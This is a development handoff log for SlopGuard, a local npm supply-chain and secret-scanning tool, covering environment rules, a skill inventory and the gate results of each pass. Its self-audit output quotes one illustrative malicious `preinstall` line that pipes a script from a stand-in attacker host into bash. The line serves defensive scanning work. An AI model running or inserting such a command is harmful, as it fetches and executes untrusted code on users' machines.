# SlopGuard — Handoff

Read `ARCHITECTHANDOFF.md` first. It holds the locked roadmap, invariants, token contract, schemas and
route map. This file holds the operating rules for whoever picks up the terminal next.

Roles: Xavi (Lead Software Architect) issues 4-section specs. Iniesta / Freebuff (Windows 11 Terminal
Executor) runs commands, gates, Playwright audits and document updates.

---

## 1. Environment and Local Storage Rules

| Item | Value |
| --- | --- |
| Repository root | `C:\Projects\slopguard` — work only inside this path |
| Shell | Git Bash on Windows 11 (POSIX syntax: `ls`, `mv`, `rm`, `cp`; forward-slash paths) |
| Package manager | `npm` only. Do not create `pnpm-lock.yaml`, `yarn.lock` or `bun.lockb` |
| Node.js | `v24.22.0` |
| npm | `11.19.1` |
| Git | `2.56.0.windows.2` |
| PowerShell | `5.1.26100.9818`, invoked as `powershell.exe -NoProfile -Command` |
| Telemetry | `$env:DISABLE_TELEMETRY = "1"` on every `npx skills` invocation |
| Persistent state | `.slopguard/audit.json` (local file, `schemaVersion: "1.0.0"`) |
| Benchmark report | `.slopguard/benchmark-report.json` (Pass 5) |
| Skills | `.agents/skills/` is canonical; `.claude/skills/` is the installer's mirror |
| Line endings | LF enforced by `.gitattributes`; `core.autocrlf=false`, `core.eol=lf` |

Local storage rules:
1. `.slopguard/` is runtime state, created on demand, never committed. Add it to `.gitignore` in Pass 1.
2. Writes to `audit.json` go through `.slopguard/audit.json.tmp` then an atomic rename. Never write the
   store in place.
3. A `.slopguard/audit.json.tmp` present at startup means an interrupted write; discard it.
4. Record caps: `MAX_AUDIT_RECORDS = 500` per scan array, 20 benchmark runs.
5. No cloud database, no hosted auth, no account, no telemetry from the product itself.

## 2. Windows Hygiene Rules

1. Bind every dev server and dashboard to `127.0.0.1`. Never `0.0.0.0` — it prompts Windows Defender
   Firewall and exposes the local dashboard to the LAN.
2. Every path under `/public/**` is strictly lowercase and referenced with exact case in code. Windows
   resolves case-insensitively; the deployment target does not.
3. Do not depend on symlinks. Install skills and packages with `--copy` / normal npm install so no
   elevated "Developer Mode" is required.
4. All `git` subprocess calls use argument arrays: `execFileSync('git', ['diff', '--cached'], { shell: false })`.
   Never interpolate a path into a shell string.
5. Path checks resolve with `node:path` and reject anything outside the resolved `repoRoot` plus a
   separator. Block `..`, absolute escapes and UNC paths.
6. Any regex scanning untrusted file content must respect `MAX_SCAN_LINE_LENGTH = 4096`.
7. Do not drive the user's real mouse, keyboard or screen. A UI audit uses the automated browser and the
   Playwright CLI, not synthetic desktop input.
8. Clean up: no stray `.tmp-*` files, no orphaned dev servers. Verify teardown and report `http=000`
   rather than claiming a port is free.

## 3. Verified Skill Usage Matrix

Source of truth: `ls -1 .agents/skills` executed on 2026-11-29. 76 folders. This table is identical to
`ARCHITECTHANDOFF.md` Section A.4.

| Skill folder | Applies to |
| --- | --- |
| agent-security-audit | 0, 4 |
| ask-matt | 0 |
| audit-ai-design-slop | 1, 4 |
| brainstorming | 0, 1, 4 |
| chief-of-staff | 0–5 |
| claude-handoff | 0 |
| code-review | 2, 3, 4, 5 |
| code-review-security | 2, 3, 4 |
| codebase-design | 1 |
| diagnosing-bugs | 1–5 |
| diagnosing-superpowers | 0, 5 |
| differential-review | 2, 3, 5 |
| dispatching-parallel-agents | 2–5 |
| domain-modeling | 1 |
| executing-plans | 1–5 |
| finishing-a-development-branch | 5 |
| frontend-design | 1, 4 |
| git-guardrails-claude-code | 3 |
| grill-me | 0 |
| grill-with-docs | 0, 1 |
| grilling | 0 |
| handoff | 0–5 |
| humanizer | 5 |
| implement | 1–5 |
| implement-spec | 1–5 |
| improve-codebase-architecture | 1, 4 |
| loop-me | 0 |
| migrate-to-shoehorn | 2 |
| no-ai-design-slop | 1, 4 |
| nodejs-cli-best-practices | 2, 3 |
| playwright-best-practices | 4, 5 |
| playwright-cli | 4, 5 |
| pr | 5 |
| property-based-testing | 2, 3, 5 |
| prototype | 1, 4 |
| receiving-code-review | 2–5 |
| requesting-code-review | 2–5 |
| research | 0–4 |
| retro | 5 |
| scaffold-exercises | not scheduled |
| secrets-detection-patterns | 3 |
| security-best-practices | 1, 2, 3, 4 |
| security-review | 2, 3, 5 |
| security-threat-model | 0, 2, 3 |
| setup-matt-pocock-skills | 0 |
| setup-pre-commit | 3 |
| setup-ts-deep-modules | 1 |
| sharp-edges | 2, 3 |
| skill-scanner | 0 |
| software-factory | 0 |
| stride-analysis-patterns | 0, 2, 3 |
| subagent-driven-development | 2–5 |
| systematic-debugging | 1–5 |
| tdd | 1–5 |
| teach | 5 |
| test-driven-development | 1–5 |
| to-questionnaire | 0 |
| to-spec | 0, 1 |
| to-tickets | 0, 1 |
| triage | 0 |
| using-git-worktrees | 1 |
| using-superpowers | 0–5 |
| vercel-composition-patterns | 1, 4 |
| vercel-react-best-practices | 1, 4 |
| verification-before-completion | 0–5 |
| wait-what | 0–5 |
| wayfinder | 0 |
| web-design-guidelines | 1, 4 |
| webapp-testing | 4, 5 |
| wizard | 0, 3 |
| writing-beats | 5 |
| writing-for-agents | 0, 5 |
| writing-fragments | 5 |
| writing-plans | 0, 1 |
| writing-shape | 5 |
| writing-skills | 0 |

Rules for using this table: the first line of every executor prompt is `Load skills: <folders>` using
only names above; never invent a folder name; a name absent from this table does not exist in this repo.

## 4. Sequential Dev Port Table

| Pass | URL | Purpose | Teardown check |
| --- | --- | --- | --- |
| 1 | `http://127.0.0.1:3001` | Next.js app shell | `curl -s -o /dev/null -w "http=%{http_code}\n" http://127.0.0.1:3001` → `http=000` |
| 2 | `http://127.0.0.1:3002` | CLI scanner verification surface | same check on 3002 |
| 3 | `http://127.0.0.1:3003` | Gatekeeper verification surface | same check on 3003 |
| 4 | `http://127.0.0.1:3004` | `slopguard ui` dashboard | same check on 3004 |
| 5 | `http://127.0.0.1:3005` | Benchmark report surface | same check on 3005 |
| 6.4 | `http://127.0.0.1:3010` | Dashboard: Project Status tab + plain-English revamp | same check on 3010 |
| 6.5 | `http://127.0.0.1:3011` | `/status` shell-guard state sync after the action button | same check on 3011 |

One port per pass, never concurrently. `http=000` means the port is closed and teardown is confirmed;
it is not a success signal for a running server.

## 5. 2-Strike Rule

If any command or verification gate fails twice in a row, halt immediately. Report:
1. The exact command, unwrapped and unmodified.
2. The exit code.
3. Raw `stderr` and `stdout` verbatim.
4. Every file touched on disk during the attempt.

Then wait for Xavi. No third attempt and no improvised workaround. Changing flags or retrying with a
different approach is a new attempt, and the halt still stands until Xavi rules on it.

## 6. Pass 0 Execution Log

Environment probe:

```
v24.22.0
11.19.1
git version 2.56.0.windows.2
5.1.26100.9818
```

Bootstrap:

```
mkdir -p /c/Projects/slopguard && cd /c/Projects/slopguard
# directory existed empty; .git absent
git init -b main          → Initialized empty Git repository in C:/Projects/slopguard/.git/
git config core.autocrlf false
git config core.eol lf
```

`npx --yes skills add --help` confirmed the supported non-interactive project flags before any install:
`-y/--yes`, `--copy`, `-s/--skill`, `-l/--list`, `-a/--agent`; `-g` omitted so installs stay at project
scope. `--copy` was used throughout to avoid Windows symlink permissions.

Skill installation (all inside `C:\Projects\slopguard`, all with `DISABLE_TELEMETRY=1`):

| Source | Skill selection | Installed |
| --- | --- | --- |
| `obra/superpowers` | all | 15 |
| `mattpocock/skills` | all | 39 |
| `vercel-labs/agent-skills` | `vercel-react-best-practices`, `web-design-guidelines`, `vercel-composition-patterns` | 3 |
| `anthropics/skills` | `frontend-design`, `webapp-testing` | 2 |
| `microsoft/playwright-cli` | `playwright-cli` | 1 |
| `currents-dev/playwright-best-practices-skill` | `playwright-best-practices` | 1 |
| `blader/humanizer` | `humanizer` | 1 |
| `mengto/skills` (from `skills find anti-slop`) | `no-ai-design-slop`, `audit-ai-design-slop` | 2 |
| `trailofbits/skills` | `property-based-testing`, `sharp-edges`, `differential-review` | 3 |
| `openai/skills` | `security-best-practices`, `security-threat-model` | 2 |
| `getsentry/skills` | `security-review`, `skill-scanner` | 2 |
| `lirantal/nodejs-cli-apps-best-practices` | `nodejs-cli-best-practices` | 1 |
| `wshobson/agents` | `stride-analysis-patterns` | 1 |
| `redhatproductsecurity/prodsec-skills` | `secrets-detection-patterns` | 1 |
| `owasp/secure-agent-playbook` | `code-review-security`, `agent-security-audit` | 2 |

Total: 76 skills, written by the installer directly to both `.agents/skills/<name>` and
`.claude/skills/<name>` (`--copy` mode), so no manual reconciliation copy was needed.

Install notes:
- `insecure-defaults` requested for `trailofbits/skills` does not exist upstream. A `--list --full-depth`
  query for `insecure` returned no match, so it was not installed. The packed replacement is
  `sharp-edges`, which covers error-prone defaults.
- `openai/skills` exposes `security-best-practices` and `security-threat-model` at top level; no tree-URL
  install was needed.
- `mengto/skills` emitted YAML parse skip warnings for unrelated illustration and VFX skills in that
  repository; the two selected anti-slop skills installed cleanly and those warnings do not affect this
  repo's inventory.
- `scaffold-exercises` arrived with the `mattpocock/skills` bundle and is retained but unscheduled.

Self-audit (17 script files, 76 `SKILL.md` files):

```
=== PIPE-TO-SHELL HITS ===
.agents/skills/security-review/references/supply-chain.md:258:  "preinstall": "curl https://attacker.com/script.sh | bash",  // DANGEROUS
=== EXFIL PATTERN HITS ===
=== base64-exec HITS ===
```

Verdict: clean. The one match is an illustrative malicious `preinstall` snippet inside a security
reference document, not executable code. No credential-reading network calls and no base64 piped into a
shell exist in any installed skill script.

Files authored in Pass 0: `.gitattributes`, `ARCHITECTHANDOFF.md`, `PRD.md`, `STATUS.md`, `HANDOFF.md`.
No `package.json`, no `src/`, no Next.js app at that time. The scaffold arrived in Pass 1.

## 7. Pass 1 Execution Log

Objective: repository scaffold and design foundation on `127.0.0.1:3001`, docs only for behavior —
no scanner logic yet.

Baseline commit: `7ab2100` `chore(pass-0): initialize repo, skill inventory, and architecture
contracts`, created with `git add .gitattributes .gitignore ARCHITECTHANDOFF.md PRD.md STATUS.md
HANDOFF.md skills-lock.json .agents .claude`. Git printed CRLF-to-LF normalization warnings for the
installed skill files; that is the configured behaviour, not a defect.

Install: `npm install --no-audit --no-fund` added 428 packages in about one minute. Resolved:
`next 16.4.6`, `react 19.3.1`, `tailwindcss 4.3.5`, `vitest 3.2.7`, `typescript 5.9.3`.
`npx playwright install chromium` exited 0.

Gates, in execution order:

| Gate | Command | Result |
| --- | --- | --- |
| Line endings | `git check-attr text eol -- src/app/page.tsx` | `text: set`, `eol: lf` |
| Types | `npx tsc --noEmit` | exit 0, no diagnostics |
| Units | `npm test` | 14/14 passing in 2 files |
| Lint | `npm run lint` | exit 0, zero warnings |
| Build | `npm run build` | exit 0, routes `/`, `/api/audit`, `/benchmark`, `/secrets`, `/supply-chain` |
| E2E | `npx playwright test` | 12/12 passing, both viewports, 0 console errors, 0 overflow |
| Hex hygiene | `grep -rnE "#[0-9a-fA-F]{3,8}" src/ --exclude="theme.ts"` | `ZERO_INLINE_HEX_CONFIRMED` |
| Public case | `find public -maxdepth 3 \| grep -E "[A-Z]"` | `PUBLIC_LOWERCASE_CONFIRMED` |
| Markers | `grep -rnE` sweep for unfinished-work marker words across `src/`, `tests/` and the docs | `ZERO_PLACEHOLDERS_CONFIRMED` |
| Temp files | `find . -maxdepth 3 -name ".tmp-*"` | no output |
| Teardown | `curl -s -o /dev/null -w "http=%{http_code}\n" http://127.0.0.1:3001` | `http=000` |
| Package manager | `ls pnpm-lock.yaml yarn.lock bun.lockb` | none present (`NPM_ONLY_CONFIRMED`) |

Observations worth carrying into Pass 2:

1. The Next.js build prints an advisory that `path.resolve(repoRoot)` in `audit-store.ts` traces the
   project root into the server bundle. This is deliberate: the store must resolve the caller's
   repository at runtime. Build exits 0 and the route table is correct, so the advisory is accepted
   rather than suppressed with an ignore comment.
2. `git check-attr` reports `text: set` for `*.ts`, not `text: auto`. The explicit `*.ts text eol=lf`
   rule in `.gitattributes` is stricter than the catch-all and is the intended outcome.
3. Playwright builds and starts its own server (`npm run build && npm run start`) with
   `reuseExistingServer: false`, so a green run proves port 3001 was free beforehand and the server
   shut down afterwards.
4. `favicon.ico` was generated by a single `node -e` invocation writing a 32x32 32-bpp ICO (4286 bytes)
   directly to `public/`; no intermediate file was created, and the `.tmp-*` scan confirmed none.

Next: Pass 2 on `127.0.0.1:3002` — `slopguard check` and `slopguard audit` with the injected
`RegistryClient`.

## 8. Pass 2 Execution Log

Objective: `slopguard check` and `slopguard audit` over an injected `RegistryClient`, deterministic
offline, extractable from a terminal. `3002` stays closed: the CLI serves no HTTP surface.

Pre-flight: `pwd` = `/c/Projects/slopguard`; `127.0.0.1:3001` closed (`http=000`); `.agents/skills/`
reconciled against Xavi's three Explorer screenshots — 31 + 31 + 13 visible folders plus
`writing-skills` = 76, matching `ls -1 .agents/skills | wc -l` exactly. Section A of
`ARCHITECTHANDOFF.md` now carries that 76-name list at the top of the file.

Module map (`src/lib/supply-chain/`):

| Module | Responsibility |
| --- | --- |
| `package-validator.ts` | `validatePackageName`, `buildRegistryPackageUrl`; rejects non-printable, uppercase, `%`, `\`, `..`, multi-slash and bad scopes before a URL exists |
| `levenshtein.ts` | `computeLevenshteinDistance` (two-row DP), `findTyposquatMatch` (distance 1–2 against `TOP_NPM_CORPUS`, scope stripped, exact members never flagged) |
| `registry-client.ts` | `createMockRegistryClient` (fixtures pinned to `MOCK_REGISTRY_REFERENCE_DATE`, no clock, no socket) and `createLiveRegistryClient` (validate first, `redirect: "manual"`, streaming byte cap, 404 → `exists: false`) |
| `lifecycle-analyzer.ts` | `analyzeLifecycleScripts`; line-split, truncate at `MAX_SCAN_LINE_LENGTH`, lowercase, `String.includes` — no regex over untrusted text |
| `scorer.ts` | `scorePackageSupplyChain`; `SUPPLY_CHAIN_WEIGHTS` summed, clamped `[0, 100]`, severity bands, `BLOCK_MIN` |
| `scanner.ts` | `resolveManifestPath`, `readManifestDependencies`, `runSupplyChainScan`; containment checked on both the written and real path |
| `src/cli/index.ts` | `parseArgs` entrypoint; `--json` writes one document to stdout, diagnostics to stderr, no stack traces |

Gates, in execution order:

| Gate | Command | Result |
| --- | --- | --- |
| Types | `npx tsc --noEmit` | exit 0 |
| Units | `npm test` | 74/74 passing in 5 files (14 carried over, 60 new) |
| Lint | `npm run lint` | exit 0, zero warnings |
| Build | `npm run build` | exit 0, same accepted tracing advisory as Pass 1 |
| Clean check | `npx tsx src/cli/index.ts check react --offline --json` | `score 0`, `LOW`, `EXIT=0` |
| Slopsquat check | `npx tsx src/cli/index.ts check react-dom-router-pro-x --offline --json` | `score 95`, `CRITICAL`, `blocked true`, `EXIT=1` |
| Hex hygiene | `grep -rnE "#[0-9a-fA-F]{3,8}" src/ --exclude="theme.ts"` | `ZERO_INLINE_HEX_CONFIRMED` |
| Public case | `find public -maxdepth 3 \| grep -E "[A-Z]"` | `PUBLIC_LOWERCASE_CONFIRMED` |
| Markers | marker sweep across `src/`, `tests/` and the docs | `ZERO_PLACEHOLDERS_CONFIRMED` |
| Temp files | `find . -maxdepth 3 -name ".tmp-*"` | no output |
| Teardown | `curl` on `3001` and `3002` | `http=000` both |

Observations worth carrying into Pass 3:

1. `--offline` freezes the age clock at `MOCK_REGISTRY_REFERENCE_DATE`. Without that, "published N days
   ago" drift would make the determinism gate time-dependent. Mock fixtures store days-before-reference
   rather than literal dates, so the bands never rot.
2. The live adapter leaves `weeklyDownloads` as `null`. The npm packument carries no download counts, and
   an unknown metric must not raise a signal — so `LOW_WEEKLY_DOWNLOADS` is an offline/fixture signal
   only until Pass 3+ adds a download source.
3. `RegistryClientError` carries a `code`, so the CLI can map a failed request to exit `2` with a single
   actionable line instead of a stack trace.
4. `tsx` resolves the `@/` alias from `tsconfig.json`; the test helper pins `TSX_TSCONFIG_PATH` so the CLI
   still resolves it when the working directory is a temporary repo root.
5. `check` rejects an invalid name locally and still scores the valid ones, returning exit `2` because a
   runtime error outranks a policy violation. `audit` refuses the whole run when the manifest is outside
   `repoRoot`.

Next: Pass 3 on `127.0.0.1:3003` — `slopguard scan-staged` and `slopguard install-hook`, the
`SG-SEC-001`..`SG-SEC-010` rules and the POSIX pre-commit hook.

## 9. Pass 3 Execution Log

Objective: block staged secret files and staged secret lines before a commit exists, redact everything
that reaches disk, and install the hook that enforces it. `3003` stays closed: a pre-commit hook is not
a service.

Pre-flight: `pwd` = `/c/Projects/slopguard`; `ls -1 .agents/skills | wc -l` = `76`; `3001=000`,
`3002=000`, `3003=000`. `src/lib/constants/theme.ts` untouched; no inline hex introduced.

Module map (`src/lib/secrets/`):

| Module | Responsibility |
| --- | --- |
| `staged-file-policy.ts` | `evaluateStagedFilePath`; allowlist first, then patterns; basename-only, case-insensitive |
| `entropy.ts` | `calculateShannonEntropy` (base-2, O(n)), `isDummySecretValue` |
| `rules.ts` | `evaluateSecretRules`; SG-SEC-001..010, one hit per rule per line, redaction inside the matcher |
| `diff-parser.ts` | `scanStagedDiffContent`; target path, hunk line numbers, added lines only, per-line cap |
| `git-gatekeeper.ts` | `runStagedSecretScan`; work-tree probe + two `execFileSync` queries, atomic persistence |
| `hook-installer.ts` | `installPreCommitHook`; `.git` dir or `gitdir:` pointer, LF POSIX script, `0o755`, force guard |

Gates, in execution order:

| Gate | Command | Result |
| --- | --- | --- |
| Types | `npx tsc --noEmit` | exit 0 |
| Units | `npm test` | 108/108 in 7 files (74 carried, 34 new) |
| Lint | `npm run lint` | exit 0, zero warnings |
| Build | `npm run build` | exit 0, five routes, same accepted advisory |
| Pass 2 clean regression | `check react --offline --json` | `EXIT=0` |
| Pass 2 block regression | `check react-dom-router-pro-x --offline --json` | `score 95`, `EXIT=1` |
| Staged scan | `npx tsx src/cli/index.ts scan-staged --json` | `stagedFileCount 0`, `exitCode 0` |
| Hex hygiene | `grep -rnE "#[0-9a-fA-F]{3,8}" src/ --exclude="theme.ts"` | `ZERO_INLINE_HEX_CONFIRMED` |
| Public case | `find public -maxdepth 3 \| grep -E "[A-Z]"` | `PUBLIC_LOWERCASE_CONFIRMED` |
| Markers | marker sweep across `src/`, `tests/` and the docs | `ZERO_PLACEHOLDERS_CONFIRMED` |
| Temp files | `find . -maxdepth 3 -name ".tmp-*"` | no output |
| Teardown | `curl` on `3001`, `3002`, `3003` | `3001=000  3002=000  3003=000` |

Observations worth carrying into Pass 4:

1. Two test expectations from Pass 2 had to change because Pass 3 changed the contract: `scan-staged`
   is no longer a later-pass stub (that check now targets `ui`), and a `TOKEN=<github-token>` line is
   correctly reported twice — `SG-SEC-003` for the token, `SG-SEC-010` for the long high-entropy value
   on the same line. Both assertions were tightened rather than loosened.
2. Outside a repository, `git diff --cached` degrades to `--no-index` and prints a usage dump. A
   `git rev-parse --is-inside-work-tree` probe runs first so the CLI reports
   `<path> is not inside a git work tree` on one line with exit `2`.
3. The installed hook prefers the absolute toolchain that installed it, so it works in a worktree or
   submodule without `node_modules`; `node_modules/.bin/tsx` and then `npx --no-install tsx` are
   fallbacks. `TSX_TSCONFIG_PATH` is exported inside the hook for the same reason the CLI tests pin it.
4. Findings carry `scriptName`-free, content-free detail: `{ ruleId, ruleName, file, line, preview,
   entropyBits }`. The raw match is dropped inside `rules.ts`, so no downstream surface can leak it.
5. The hook test writes its own scratch repository in `os.tmpdir()` and commits with
   `-c commit.gpgsign=false`, so a signing-configured global config cannot make the gate flaky.

Next: Pass 4 on `127.0.0.1:3004` — `slopguard ui`, the four dashboard routes wired to
`.slopguard/audit.json`, compound components and token-only styling.

## 10. Pass 4 Execution Log

Objective: a local SOC-style dashboard over `.slopguard/audit.json`, a real benchmark runner behind a
loopback-only API, and `slopguard ui` that can only bind `127.0.0.1`. `3004` is the only port this pass
opens, and Playwright's managed server owns it.

Pre-flight: `pwd` = `/c/Projects/slopguard`; 76 skills; `3001`–`3004` all `http=000`; baseline
108/108 units and `tsc` exit 0 recorded before the first edit.

New modules:

| Module | Responsibility |
| --- | --- |
| `src/lib/dashboard/audit-view.ts` | `loadAuditStore` (never throws) + the four view builders + `formatPercent` |
| `src/lib/benchmark/runner.ts` | 20 deterministic fixtures across six categories, each calling the real detector |
| `src/lib/api/loopback.ts` | loopback host/origin guard for both API routes |
| `src/lib/api/benchmark-handler.ts` | method/origin/body/path decision table, then run + persist |
| `src/lib/ui/ui-server.ts` | port validation, `-H 127.0.0.1` argument builder, spawn + exit mapping |
| `src/lib/constants/ui.ts` | `UI_HOST`, `DEFAULT_UI_PORT`, port range, loopback hostnames |
| `src/components/dashboard/*` | `DataTable`, `Badge`, `Metrics`, `SignalDrawer`, `BenchmarkRunner`, `views.tsx`, `tokens.ts` |

Gates, in execution order:

| Gate | Command | Result |
| --- | --- | --- |
| Types | `npx tsc --noEmit` | exit 0 |
| Units | `npm test` | 143/143 in 10 files (108 carried, 35 new) |
| Lint | `npm run lint` | exit 0, zero warnings |
| Build | `npm run build` | exit 0, `/api/benchmark/run` added |
| E2E | `npx playwright test` | 26/26 in 12.5s across both viewports |
| Pass 2 clean | `check react --offline --json` | exit 0 |
| Pass 2 block | `check react-dom-router-pro-x --offline --json` | `score 95`, exit 1 |
| Hex hygiene | `grep -rnE "#[0-9a-fA-F]{3,8}" src/ --exclude="theme.ts"` | `ZERO_INLINE_HEX_CONFIRMED` |
| Public case | `find public -maxdepth 3 \| grep -E "[A-Z]"` | `PUBLIC_LOWERCASE_CONFIRMED` |
| Markers | marker sweep across `src/`, `tests/` and the docs | `ZERO_PLACEHOLDERS_CONFIRMED` |
| Temp files | `find . -maxdepth 3 -name ".tmp-*"` | no output |
| Teardown | `curl` on `3001`–`3004` | `http=000` on all four |

Observations worth carrying into Pass 5:

1. Compound components are namespaced subcomponents (`DataTable.Root`, `Badge.Severity`,
   `Metrics.Item`). No React context is involved, so every one of them works as a Server Component; only
   `BenchmarkRunner` is a client boundary.
2. Colour is a lookup, not a choice: `tokens.ts` maps tone → `THEME_TOKENS` and components apply it with
   inline `style`, which is why zero hex literals exist in `.tsx` while severity badges stay exact.
3. The E2E XSS assertion had to exclude Next's hydration flight payload, which legitimately contains the
   escaped attack string as JSON data. The real check is: no `img[onerror]` node, no unescaped tag in
   `innerHTML`, no script outside `self.__next_f`, and zero dialogs.
4. E2E seeding writes `.slopguard/audit.json`, backs up any pre-existing file, and restores it in
   `afterAll` — the suite never destroys real scan history.
5. `POST /api/benchmark/run` refuses path-like keys at any depth before running anything, so the runner
   can never be pointed at a caller-chosen file.

Next: Pass 5 on `127.0.0.1:3005` — the locked 60-fixture suite in `tests/security/`, a reproducible
`.slopguard/benchmark-report.json`, measured p95 latency and the portfolio README.

## 11. Pass 5 Execution Log

Objective: lock the 60-fixture adversarial suite, prove reproducibility and latency, harden the seven items
found in the Pass 4 review, and ship a portfolio README whose numbers cannot drift from the baseline.

Pre-flight: `pwd` = `/c/Projects/slopguard`; 76 skills; all 18 named skills verified; `3001`–`3005` all
`http=000`; Passes 1–4 committed as `b1de176` before the first Pass 5 edit.

Hardening, in execution order:

| Item | Change |
| --- | --- |
| Atomic write | unique `.tmp.<pid>.<counter>` name; bounded retry on Windows `EPERM`/`EBUSY`; temp removed on final failure |
| Manifest path | case-insensitive containment on `win32`; reserved device names (`CON`, `NUL`, `com1.txt`) refused; 5 MiB size cap before reading |
| Manifest JSON | a UTF-8 BOM is stripped before `JSON.parse` |
| Levenshtein | length-difference pruning returns `maxDistance + 1` before allocating DP rows |
| Git plumbing | `-c core.quotePath=false` + `-z` for staged names, so `café/.env` is never octal-escaped |
| Hook path | POSIX single-quoting (`'C:/Program Files/nodejs/node.exe'`), so spaces and `$` stay literal |
| Dummy secrets | markers anchored at value start with a dummy-only remainder, so `changemeZx9Qm2…` is still a secret |
| Lifecycle matching | whole-token matching instead of substring, so `finish.js`/`publish` are not shells |
| Page guard | `src/proxy.ts` (Next.js 16.4.6 convention — the build prints `ƒ Proxy (Middleware)`), 403 for any non-loopback host |
| Benchmark API | `application/json` required with a body (415), any non-empty key refused (400), in-process mutex (409), `Origin: null` refused |

New modules:

| Module | Responsibility |
| --- | --- |
| `src/lib/benchmark/fixtures.ts` | 60 fixtures (`SC/TS/LC/SEC/PATH/ENT` × 10), runtime-assembled secrets, corpus digest |
| `src/lib/benchmark/report.ts` | deterministic vs measurement split, README block sync |
| `src/cli/bench.ts` | `npm run bench` with `--repeat`, `--assert-identical`, `--write-baseline` |
| `src/proxy.ts` | loopback page guard |
| `benchmarks/baseline.json` | committed deterministic baseline |
| `tests/security/adversarial-benchmark.test.ts` | reproducibility, latency budget, leakage, README sync |

Gates, in execution order:

| Gate | Command | Result |
| --- | --- | --- |
| Types | `npx tsc --noEmit` | exit 0 |
| Tests | `npm test` | 153/153 in 11 files | 
| Lint | `npm run lint` | exit 0, zero warnings |
| Build | `npm run build` | exit 0, `ƒ Proxy (Middleware)` in the route table |
| E2E | `npx playwright test` | 26/26 in 13.4s on `127.0.0.1:3005` |
| Benchmark | `npm run bench -- --write-baseline --repeat 2 --assert-identical` | exit 0, byte-identical |
| Pass 2 clean | `check react --offline --json` | exit 0 |
| Pass 2 block | `check react-dom-router-pro-x --offline --json` | `score 95`, exit 1 |

Observations worth carrying into any future pass:

1. The dashboard port moved from `3004` to `3005` in `DEFAULT_UI_PORT`, the CLI help, `playwright.config.ts`
   and the E2E origins, so the next pass reuses `3006` rather than reusing `3005`.
2. `src/proxy.ts` is the Next.js 16 name for middleware; `middleware.ts` is deprecated and would warn.
3. Secret fixtures are assembled from fragments. Adding a secret means adding fragments to `SECRET_SAMPLES`,
   never a contiguous blob, or the repository's own hook blocks its own commit.
4. `benchmarks/baseline.json` is the single source of truth for the README table: `--write-baseline` rewrites
   both, and `adversarial-benchmark.test.ts` fails if they diverge.

Final Git state: Pass 5 committed, after Pass 0 `7ab2100` and Passes 1–4 `b1de176`; `git status --short`
is empty. (The Pass 5 SHA is read from `git log`, not stored in this file: an amend rewrites its own hash.)

## 12. Pass 6 Execution Log — 1-Click Launch & Project Onboarding

Objective: make the dashboard double-clickable and let one button protect a local project, with no
security invariant weakened.

Pre-flight: `pwd` = `/c/Projects/slopguard`; 76 skills; `3001`–`3005` all `http=000`; Passes 0–5
committed before the first Pass 6 edit.

| Gate | Command | Result |
| --- | --- | --- |
| Types | `npx tsc --noEmit` | exit 0 |
| Tests | `npm test` | 180/180 in 12 files |
| Lint | `npm run lint` | exit 0, zero warnings |
| Build | `npm run build` | exit 0, `ƒ Proxy (Middleware)` plus `ƒ /api/project/{action,browse,discover}` |
| E2E | `npx playwright test` | 34/34 in 15.2 s on `127.0.0.1:3006` |

Delivered:

| Area | Change |
| --- | --- |
| Launch | `ui --open` / `--no-open`; `openLoopbackBrowser` refuses anything but `http://127.0.0.1:<port>` and uses `cmd.exe /c start` with `shell: false` |
| Readiness | the launcher polls `/api/audit` (30 s budget, 250 ms interval) before it opens the browser |
| Port | `DEFAULT_UI_PORT` `3006`; Playwright, E2E origins and CLI help follow; `3001`–`3005` stay retired |
| Batch | `start-slopguard.bat` at the repo root; `*.bat` pinned to LF in `.gitattributes` |
| Discovery | `discoverLocalProjects` (alphabetical, capped at 25) with package.json / Git / hook-status facts |
| Picker | `openNativeFolderDialog` via `powershell.exe … FolderBrowserDialog`, `shell: false`, 60 s timeout, initial folder as `$args[0]` |
| Actions | `audit`, `scan-staged`, `install-hook`, and `protect` as their one-click sequence |
| API | loopback-only `/api/project/discover|browse|action`, `403` foreign origin, `415` non-JSON, `400` bad payload or path, `Cache-Control: no-store` |
| UI | `ProjectLauncher` in the “Protect a Project (1-Click Setup)” panel above the posture metrics |

Observations worth carrying into any future pass:

1. `3007` is now the dashboard port; the next pass uses `3008`, and `3001`–`3007` are retired.
2. `node:util` `parseArgs` needs `allowNegative: true` for `--no-open` to resolve as `false`; without
   it the flag is silently ignored and the browser opens anyway.
3. An injected browser opener is the only safe way to unit-test `--open`: the default opener launches
   `cmd.exe`, and a unit test must never pop a real window.
4. A discovered-project fixture must be a real directory for `git init`; a missing `cwd` surfaces as
   `spawnSync git ENOENT`, not an honest validation error.
5. The project API persists into the **target project's** `.slopguard/audit.json` (`repoRoot: projectDir`)
   **and** mirrors the same records into SlopGuard's central `.slopguard/audit.json`, because that is the
   store the dashboard renders. Without the mirror, a fresh 1-click protect left `/supply-chain` and
   `/secrets` empty.

Final Git state after Pass 6: Passes 0–5 committed before it, Pass 6 committed last, `git status --short`
empty. (The Pass 6 SHA is read from `git log`, not stored in this file: an amend rewrites its own hash.)

---

## 13. Pass 6.1 Execution Log — Sequential Plain-English Onboarding, 16 MiB Cap & Central Audit Sync

Objective: make the 1-click flow usable by people with no security background — a separate jargon-free
`Step 1 → Step 2 → Step 3` section, a Live registry default that actually works against real npm, and
dashboard visibility for the scans a 1-click protect just ran — with no Pass 0–6 invariant weakened.

Pre-flight: `pwd` = `/c/Projects/slopguard`; 76 skills; `3001`–`3007` all `http=000`; Passes 0–6 committed
before the first Pass 6.1 edit.

| Gate | Command | Result |
| --- | --- | --- |
| Types | `npx tsc --noEmit` | exit 0 |
| Tests | `npm test` | 183/183 in 12 files |
| Lint | `npm run lint` | exit 0, zero warnings |
| Build | `npm run build` | exit 0, all four routes plus `ƒ /api/project/{action,browse,discover}` |
| E2E | `npx playwright test` | 34/34 in 14.8 s on `127.0.0.1:3007` |

Delivered:

| Area | Change |
| --- | --- |
| Cap | `MAX_REGISTRY_RESPONSE_BYTES` = `16_777_216`; the streamed-body abort and the 5 s request timeout are untouched |
| Sync | `syncProjectAuditToCentral` merges project records into SlopGuard's central store by id; re-syncing unchanged scans is a no-op |
| Wiring | `executeProjectAction` mirrors after `audit` and `scan-staged`; `centralRoot` is injectable so unit tests stay hermetic |
| UX | `ProjectLauncher` is now `Step 1` pick → `Step 2` protect → `Step 3` plain-English result, with a three-bullet plain-language guide card |
| Live | `useLiveRegistry` defaults to `true`; the checkbox is labelled `Check real npm website (Live)` with an offline hint |
